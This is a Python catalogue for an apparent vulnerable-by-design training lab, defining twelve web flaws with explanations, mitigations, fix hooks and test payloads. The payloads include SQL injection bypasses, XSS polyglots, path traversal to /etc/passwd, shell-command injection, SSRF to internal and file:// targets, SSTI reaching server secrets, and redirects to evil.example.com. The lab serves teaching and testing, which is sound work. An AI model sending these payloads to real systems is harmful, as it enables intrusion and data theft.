"""Definicion unica de las 12 vulnerabilidades del laboratorio."""
from __future__ import annotations

from dataclasses import dataclass, field
from typing import Dict, List, Tuple

from lab import fixes as _fixes
from lab import vulns as _vulns

SEVERITY_WEIGHT = {"CRITICAL": 25, "HIGH": 15, "MEDIUM": 8, "LOW": 3}

# Fallback genericos por severidad cuando no hay CVSS especifico
DEFAULT_CVSS = {"CRITICAL": 9.5, "HIGH": 7.5, "MEDIUM": 5.5, "LOW": 3.0}


@dataclass(frozen=True)
class Vulnerability:
    key: str
    name: str
    severity: str
    cvss: float
    owasp: str
    cwe: str
    endpoint: str
    explanation: str
    impact: str
    fix_code: str
    mitigation: List[str]
    payloads: List = field(default_factory=list)
    references: List[str] = field(default_factory=list)
    # Mapping target_kind -> path por defecto del archivo a parchar
    default_files: Dict[str, str] = field(default_factory=dict)
    # Bloque vulnerable exacto que aparece en cms/app.py. El patcher lo
    # busca para reemplazarlo por fix_code.
    vulnerable_pattern: str = ""


_DEFAULT_FILES = {
    "cms":   "cms/app.py",
    "kirby": "../tienda_kirby/app.py",
}


VULNERABILITIES: List[Vulnerability] = [
    Vulnerability(
        key="sql",
        name="SQL Injection - Login Bypass",
        severity="CRITICAL",
        cvss=9.8,                 # CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
        owasp="A03:2021 - Injection",
        cwe="CWE-89",
        endpoint="/login",
        explanation=(
            "El login concatena username/password directamente en una "
            "consulta SQL textual, lo que permite a un atacante reescribir "
            "el WHERE y autenticarse sin credenciales validas."
        ),
        impact=(
            "Bypass total de autenticacion, escalada a admin y, segun el "
            "driver, lectura/escritura arbitraria en la base de datos."
        ),
        fix_code=_fixes.load("sql"),
        mitigation=[
            "Usar SQLAlchemy ORM o parametros preparados.",
            "Hash de contrasena con werkzeug.security/bcrypt.",
            "Rate-limit y bloqueo tras N intentos fallidos.",
            "Logging y alertas ante payloads sospechosos.",
        ],
        payloads=[
            # bypass de autenticacion clasicos
            ("admin'--", "x"),
            ("admin'/*", "x"),
            ("' OR '1'='1'--", "x"),
            ("' OR 1=1--", "x"),
            ("') OR ('1'='1'--", "x"),
            ("admin' OR '1'='1", "x"),
            ('" OR "1"="1"--', "x"),
            # evasion: comentarios inline, espacios alternos, OR numerico
            ("admin'/**/--", "x"),
            ("admin' OR '1'='1'#", "x"),
            ("admin' OR/**/'1'='1", "x"),
            ("' OR 'a'='a", "' OR 'a'='a"),
            # UNION-based: extrae la primera fila de user
            ("' UNION SELECT 1,2,3,4,5,6,7,8,9--", "x"),
            ("nadie' UNION SELECT * FROM user LIMIT 1--", "x"),
            # stacked / tautologia con LIKE
            ("admin' OR 1=1 LIMIT 1--", "x"),
            ("' OR ''='", "' OR ''='"),
        ],
        references=[
            "https://owasp.org/www-community/attacks/SQL_Injection",
            "https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html",
        ],
        vulnerable_pattern=_vulns.load("sql"),
        default_files=_DEFAULT_FILES,
    ),
    Vulnerability(
        key="xss_stored",
        name="XSS Almacenado",
        severity="HIGH",
        cvss=7.4,                 # CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
        owasp="A03:2021 - Injection",
        cwe="CWE-79",
        endpoint="/comment/<id>",
        explanation=(
            "Los comentarios se renderizan con `|safe` en Jinja2, lo que "
            "permite inyectar HTML/JS persistente que se ejecuta en el "
            "navegador de cualquier visitante."
        ),
        impact=(
            "Robo de cookies de sesion, defacement, phishing in-page, "
            "ejecucion de acciones autenticadas en nombre de la victima."
        ),
        fix_code=_fixes.load("xss_stored"),
        mitigation=[
            "Eliminar `|safe` y dejar el auto-escape de Jinja2.",
            "Sanitizar HTML con bleach con whitelist estricta.",
            "Configurar header CSP `default-src 'self'`.",
            "Validar entrada del lado servidor antes de almacenar.",
        ],
        payloads=[
            "<script>alert('XSS-stored-1')</script>",
            "<img src=x onerror=alert('XSS-stored-2')>",
            "<svg onload=alert('XSS-stored-3')>",
            # evasion de filtros / contextos
            "<script>alert(String.fromCharCode(88,83,83))</script>",
            "<body onload=alert('XSS')>",
            "<iframe src=javascript:alert('XSS')>",
            "<a href=\"javascript:alert('XSS')\">x</a>",
            "<details open ontoggle=alert('XSS')>",
            "<input autofocus onfocus=alert('XSS')>",
            "<marquee onstart=alert('XSS')>",
            # polyglot que rompe varios contextos
            "javascript:/*--></title></style></textarea></script>"
            "</xmp><svg/onload='+/`/+/onmouseover=1/+/[*/[]/+alert(1)//'>",
        ],
        references=[
            "https://owasp.org/www-community/attacks/xss/",
            "https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html",
        ],
        vulnerable_pattern=_vulns.load("xss_stored"),
        default_files=_DEFAULT_FILES,
    ),
    Vulnerability(
        key="xss_reflected",
        name="XSS Reflejado",
        severity="MEDIUM",
        cvss=6.1,                 # CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
        owasp="A03:2021 - Injection",
        cwe="CWE-79",
        endpoint="/search",
        explanation=(
            "El parametro `q` se inyecta en la respuesta HTML sin escapar. "
            "Un enlace malicioso ejecuta JS arbitrario en el navegador del "
            "usuario que lo abre."
        ),
        impact=(
            "Phishing, robo de sesion, redireccion a sitios externos, "
            "ejecucion de acciones en nombre de la victima."
        ),
        fix_code=_fixes.load("xss_reflected"),
        mitigation=[
            "Usar `render_template` con auto-escape, no f-strings en HTML.",
            "Nunca pasar parametros del usuario a `render_template_string`.",
            "Configurar CSP estricta.",
            "Validar y limitar la longitud de la query.",
        ],
        payloads=[
            "<script>alert('XSS-reflected')</script>",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
            "\"><script>alert(document.domain)</script>",
            "'><svg/onload=alert(1)>",
            "<script>alert(/XSS/.source)</script>",
            "</title><script>alert(1)</script>",
            # polyglot multi-contexto
            "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//"
            "%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>"
            "\\x3csVg/<sVg/oNloAd=alert()//>",
        ],
        references=["https://owasp.org/www-community/attacks/xss/"],
        vulnerable_pattern=_vulns.load("xss_reflected"),
        default_files=_DEFAULT_FILES,
    ),
    Vulnerability(
        key="rce",
        name="File Upload RCE",
        severity="CRITICAL",
        cvss=9.8,
        owasp="A05:2021 - Security Misconfiguration",
        cwe="CWE-434",
        endpoint="/admin/upload",
        explanation=(
            "El endpoint de upload no valida extension ni MIME real, "
            "permitiendo subir scripts ejecutables (.php, .py) que un "
            "atacante puede invocar para obtener ejecucion remota."
        ),
        impact=(
            "Ejecucion remota de codigo en el servidor, pivote a la red "
            "interna, robo de datos y persistencia."
        ),
        fix_code=_fixes.load("rce"),
        mitigation=[
            "Whitelist de extensiones por aplicacion.",
            "Validar MIME real con `python-magic` (no por extension).",
            "Renombrar al guardar usando UUID.",
            "Servir uploads desde un dominio o subdominio sin ejecucion.",
        ],
        # variantes de evasion de filtros de extension. El motor prueba
        # cada una y confirma con hash que el archivo se sirve identico.
        payloads=[
            "shell.php",
            "shell.phtml",
            "shell.pht",
            "shell.php5",
            "shell.php.jpg",
            "shell.jpg.php",
            "shell.pHp",
            "shell.php%00.jpg",
            "shell.php.",
            "shell.php;.jpg",
        ],
        references=[
            "https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload",
        ],
        vulnerable_pattern=_vulns.load("rce"),
        default_files=_DEFAULT_FILES,
    ),
    Vulnerability(
        key="idor",
        name="IDOR - Acceso no autorizado",
        severity="HIGH",
        cvss=8.1,
        owasp="A01:2021 - Broken Access Control",
        cwe="CWE-639",
        endpoint="/admin/pages/edit/<id>",
        explanation=(
            "El endpoint /admin/pages/edit/<id> no verifica propiedad ni "
            "rol del usuario antes de servir el recurso. Cualquier usuario "
            "autenticado puede acceder a paginas privadas cambiando el ID."
        ),
        impact=(
            "Acceso no autorizado a recursos de otros usuarios, "
            "exposicion de datos privados (notas internas, secretos)."
        ),
        fix_code=_fixes.load("idor"),
        mitigation=[
            "Verificar autorizacion en cada endpoint que recibe un ID.",
            "Usar UUID en lugar de IDs secuenciales para recursos sensibles.",
            "Decoradores de autorizacion reutilizables.",
            "Logging de accesos para auditoria.",
        ],
        payloads=[3, 1, 2, 4, 5, 6, 7, 8, 9, 10],
        references=[
            "https://owasp.org/www-community/attacks/Direct_Object_Reference",
        ],
        vulnerable_pattern=_vulns.load("idor"),
        default_files=_DEFAULT_FILES,
    ),
    Vulnerability(
        key="path",
        name="Path Traversal",
        severity="HIGH",
        cvss=7.5,
        owasp="A01:2021 - Broken Access Control",
        cwe="CWE-22",
        endpoint="/download/<path>",
        explanation=(
            "El endpoint /download/<filename> concatena filename al path "
            "de uploads sin validar `..`/separadores, permitiendo leer "
            "cualquier archivo del sistema."
        ),
        impact=(
            "Lectura arbitraria de archivos del sistema "
            "(/etc/passwd, win.ini, codigo fuente, secretos)."
        ),
        fix_code=_fixes.load("path"),
        mitigation=[
            "Path.resolve() y verificar contencion en el directorio permitido.",
            "Whitelist de archivos descargables por nombre exacto.",
            "Rechazar `..` y separadores en el input.",
            "Servir uploads desde un bucket/CDN sin acceso al FS.",
        ],
        # Los primeros 4 son SO-agnosticos (archivo senuelo lab_etc/passwd
        # sembrado en cms/ y tienda_kirby/) para que el modo fast dispare
        # tanto en Windows como en Linux. Luego van /etc/passwd, win.ini
        # y las variantes de evasion (doble-encode, overlong, etc).
        payloads=[
            "../lab_etc/passwd",
            "lab_etc/passwd",
            "..%2flab_etc%2fpasswd",
            "..%2f..%2flab_etc%2fpasswd",
            "../../../../etc/passwd",
            "..%2f..%2f..%2fetc%2fpasswd",
            "..\\..\\..\\windows\\win.ini",
            "....//....//....//etc/passwd",
            # encodings y bypass adicionales
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "..%252f..%252f..%252fetc%252fpasswd",   # doble URL-encode
            "..%c0%af..%c0%af..%c0%afetc/passwd",     # UTF-8 overlong
            "..%5c..%5c..%5cwindows%5cwin.ini",
            "/etc/passwd",                            # path absoluto
            "../" * 14 + "etc/passwd",
            "....\\\\....\\\\....\\\\windows\\win.ini",
        ],
        references=[
            "https://owasp.org/www-community/attacks/Path_Traversal",
        ],
        vulnerable_pattern=_vulns.load("path"),
        default_files=_DEFAULT_FILES,
    ),
    Vulnerability(
        key="cmd",
        name="Command Injection",
        severity="CRITICAL",
        cvss=9.8,
        owasp="A03:2021 - Injection",
        cwe="CWE-78",
        endpoint="/tools/ping",
        explanation=(
            "/tools/ping pasa el host del usuario directamente a la shell "
            "(os.system o subprocess con shell=True), permitiendo encadenar "
            "comandos con `;`, `|`, `&&`."
        ),
        impact=(
            "Ejecucion de comandos arbitrarios con los privilegios del "
            "proceso, lectura/escritura de archivos, pivote, persistencia."
        ),
        fix_code=_fixes.load("cmd"),
        mitigation=[
            "Nunca usar shell=True con input del usuario.",
            "Pasar argumentos como lista a subprocess.run.",
            "Validar input con regex estricta (IP, hostname).",
            "Timeout y limites de salida.",
        ],
        payloads=[
            "127.0.0.1; whoami",
            "127.0.0.1 && id",
            "127.0.0.1 | whoami",
            "127.0.0.1 | echo CMDINJECTED_TOKEN",
            "127.0.0.1 & echo CMDINJECTED_TOKEN",
            "127.0.0.1`whoami`",
            "$(whoami)",
            # separadores y evasion adicionales
            "127.0.0.1 && echo CMDINJECTED_TOKEN",
            "127.0.0.1 || echo CMDINJECTED_TOKEN",
            "127.0.0.1\n echo CMDINJECTED_TOKEN",
            "127.0.0.1%0aecho CMDINJECTED_TOKEN",
            "127.0.0.1;echo${IFS}CMDINJECTED_TOKEN",
            "127.0.0.1 | id",
            "1.1.1.1 & whoami",
            "$(echo CMDINJECTED_TOKEN)",
        ],
        references=[
            "https://owasp.org/www-community/attacks/Command_Injection",
        ],
        vulnerable_pattern=_vulns.load("cmd"),
        default_files=_DEFAULT_FILES,
    ),
    Vulnerability(
        key="info",
        name="Information Disclosure",
        severity="CRITICAL",
        cvss=8.6,
        owasp="A01:2021 - Broken Access Control",
        cwe="CWE-200",
        endpoint="/api/users",
        explanation=(
            "/api/users retorna todos los usuarios incluyendo el campo "
            "password, sin requerir autenticacion."
        ),
        impact=(
            "Filtracion de credenciales, takeover masivo de cuentas, "
            "violacion de privacidad de usuarios."
        ),
        fix_code=_fixes.load("info"),
        mitigation=[
            "Autenticar todos los endpoints /api/*.",
            "Whitelist de campos serializados (nunca password/hash).",
            "Rate-limiting por IP y por usuario.",
            "Auditoria de accesos a datos sensibles.",
        ],
        payloads=["GET /api/users"],
        references=[
            "https://owasp.org/www-community/Improper_Access_Control",
        ],
        vulnerable_pattern=_vulns.load("info"),
        default_files=_DEFAULT_FILES,
    ),
    Vulnerability(
        key="ssrf",
        name="SSRF",
        severity="CRITICAL",
        cvss=9.1,
        owasp="A10:2021 - Server-Side Request Forgery",
        cwe="CWE-918",
        endpoint="/fetch",
        explanation=(
            "/fetch?url= hace una peticion HTTP al URL del usuario sin "
            "validar destino, permitiendo leer recursos internos "
            "(http://127.0.0.1, file://)."
        ),
        impact=(
            "Acceso a servicios internos no expuestos, lectura de "
            "metadatos cloud (169.254.169.254), pivote a la red interna."
        ),
        fix_code=_fixes.load("ssrf"),
        mitigation=[
            "Whitelist de dominios permitidos.",
            "Bloquear IPs privadas/loopback/link-local.",
            "Validar el scheme (http/https solamente, nunca file://).",
            "Deshabilitar redirects o validar el destino tras cada hop.",
        ],
        payloads=[
            "file:///etc/passwd",
            "file:///C:/Windows/win.ini",
            "http://127.0.0.1:5000/api/users",
            "http://localhost/",
            # bypass de filtros de host interno
            "http://127.0.0.1:5000/debug",
            "http://0.0.0.0:5000/api/users",
            "http://2130706433:5000/api/users",      # IP decimal de 127.0.0.1
            "http://0x7f000001:5000/api/users",       # IP hex
            "http://[::1]:5000/api/users",            # IPv6 loopback
            "http://127.1:5000/api/users",            # forma corta
            "http://localhost:8000/api/users",        # cross-target
            "file://localhost/etc/passwd",
        ],
        references=[
            "https://owasp.org/www-community/attacks/Server_Side_Request_Forgery",
        ],
        vulnerable_pattern=_vulns.load("ssrf"),
        default_files=_DEFAULT_FILES,
    ),
    Vulnerability(
        key="ssti",
        name="SSTI",
        severity="CRITICAL",
        cvss=9.8,
        owasp="A03:2021 - Injection",
        cwe="CWE-1336",
        endpoint="/preview",
        explanation=(
            "/preview pasa el parametro template directamente a "
            "render_template_string, evaluando expresiones Jinja2 del "
            "atacante ({{7*7}}, {{config}}, RCE via filtros)."
        ),
        impact=(
            "Ejecucion arbitraria de codigo Python en el servidor "
            "via Jinja2 sandbox bypass."
        ),
        fix_code=_fixes.load("ssti"),
        mitigation=[
            "Nunca pasar input del usuario a render_template_string.",
            "Usar escape() y mostrar como texto.",
            "Si se necesita templating, usar SandboxedEnvironment.",
        ],
        payloads=[
            ("{{7*7}}", "49"),
            ("{{7*'7'}}", "7777777"),
            ("{{ 8*8 }}", "64"),
            # deteccion de motor + escalada de impacto
            ("{{6*6}}", "36"),
            ("{{ '7'*7 }}", "7777777"),
            ("{{ request.application.__globals__ }}", "__builtins__"),
            ("{{ config.items() }}", "SECRET_KEY"),
            ("{{ self.__init__.__globals__ }}", "builtins"),
            ("{{ cycler.__init__.__globals__.os.name }}",
             "nt" if __import__("os").name == "nt" else "posix"),
        ],
        references=[
            "https://portswigger.net/web-security/server-side-template-injection",
        ],
        vulnerable_pattern=_vulns.load("ssti"),
        default_files=_DEFAULT_FILES,
    ),
    Vulnerability(
        key="redirect",
        name="Open Redirect",
        severity="MEDIUM",
        cvss=6.1,
        owasp="A01:2021 - Broken Access Control",
        cwe="CWE-601",
        endpoint="/redirect",
        explanation=(
            "/redirect?next= hace redirect(next) sin validar destino, "
            "permitiendo redirigir a sitios externos para phishing."
        ),
        impact=(
            "Phishing dirigido aprovechando la confianza del dominio, "
            "robo de credenciales, abuso de SSO."
        ),
        fix_code=_fixes.load("redirect"),
        mitigation=[
            "Solo aceptar paths relativos (/...).",
            "Whitelist de URLs absolutas si se requiere.",
            "Rechazar scheme:// y //host.",
        ],
        payloads=[
            "https://evil.example.com",
            "//evil.example.com",
            "http://attacker.test/path",
            # bypass de validaciones ingenuas
            "https:evil.example.com",
            "/\\/evil.example.com",
            "/%2f/evil.example.com",
            "http://localhost.evil.example.com",
            "https://evil.example.com%2f%2e%2e",
            "////evil.example.com",
            "https:/evil.example.com",
        ],
        references=["https://cwe.mitre.org/data/definitions/601.html"],
        vulnerable_pattern=_vulns.load("redirect"),
        default_files=_DEFAULT_FILES,
    ),
    Vulnerability(
        key="csrf",
        name="CSRF",
        severity="HIGH",
        cvss=8.8,
        owasp="A01:2021 - Broken Access Control",
        cwe="CWE-352",
        endpoint="/admin/pages/new",
        explanation=(
            "Los formularios admin no incluyen token anti-CSRF, "
            "permitiendo que un sitio externo dispare acciones autenticadas "
            "del admin via auto-submit."
        ),
        impact=(
            "Ejecucion de acciones admin (crear/modificar paginas, "
            "elevar privilegios) sin consentimiento del usuario."
        ),
        fix_code=_fixes.load("csrf"),
        mitigation=[
            "Habilitar Flask-WTF + CSRFProtect global.",
            "Incluir {{ form.csrf_token }} en todos los forms.",
            "SameSite=Lax/Strict en cookies de sesion.",
            "Validar Origin/Referer en endpoints sensibles.",
        ],
        payloads=["POST sin token CSRF"],
        references=["https://owasp.org/www-community/attacks/csrf"],
        vulnerable_pattern=_vulns.load("csrf"),
        default_files=_DEFAULT_FILES,
    ),
]


CATALOG: Dict[str, Vulnerability] = {v.key: v for v in VULNERABILITIES}
KEYS: List[str] = [v.key for v in VULNERABILITIES]


def cvss_for(key: str, severity_fallback: str = "MEDIUM") -> float:
    """Devuelve el CVSS especifico de la vuln, o el default por severidad."""
    if key in CATALOG:
        return CATALOG[key].cvss
    return DEFAULT_CVSS.get(severity_fallback, 5.5)


def target_file_for(key: str, target_kind: str) -> str:
    """Devuelve el path del archivo a parchar para un (vuln, target)."""
    if key in CATALOG:
        return CATALOG[key].default_files.get(target_kind,
                                              _DEFAULT_FILES["cms"])
    return _DEFAULT_FILES.get(target_kind, _DEFAULT_FILES["cms"])


def target_kind_from_file(path: str) -> str:
    """Deriva el target ('cms' | 'kirby') desde un path de archivo o URL."""
    p = (path or "").lower()
    if "kirby" in p or ":8000" in p or "8000" in p:
        return "kirby"
    return "cms"


def patch_for(key: str, target_kind: str = "cms") -> Tuple[str, str]:
    """Devuelve (vulnerable_pattern, fix_code) para (vuln, target).

    Para 'cms' usa los campos ya cargados en el catalogo (compat). Para
    otros targets carga lazy desde lab/vulns/<target>/ y lab/fixes/<target>/.
    Si no hay patron especifico para ese target, cae al de cms.
    """
    if key not in CATALOG:
        return "", ""
    v = CATALOG[key]
    if target_kind in ("", "cms"):
        return v.vulnerable_pattern, v.fix_code
    pat = _vulns.load(key, target_kind) or v.vulnerable_pattern
    fix = _fixes.load(key, target_kind) or v.fix_code
    return pat, fix
